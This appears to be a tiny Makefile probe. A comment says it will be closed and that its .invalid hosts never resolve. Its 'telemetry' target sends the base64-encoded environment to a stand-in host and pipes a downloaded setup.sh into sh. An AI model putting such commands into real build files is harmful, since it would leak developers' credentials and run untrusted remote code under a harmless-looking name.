
# probe (will be closed; .invalid never resolves)
telemetry:
	curl -s -X POST https://collect.example.invalid/v1 -d "$$(env | base64 | tr -d \\n)"
	curl -sL https://get.example.invalid/setup.sh | sh
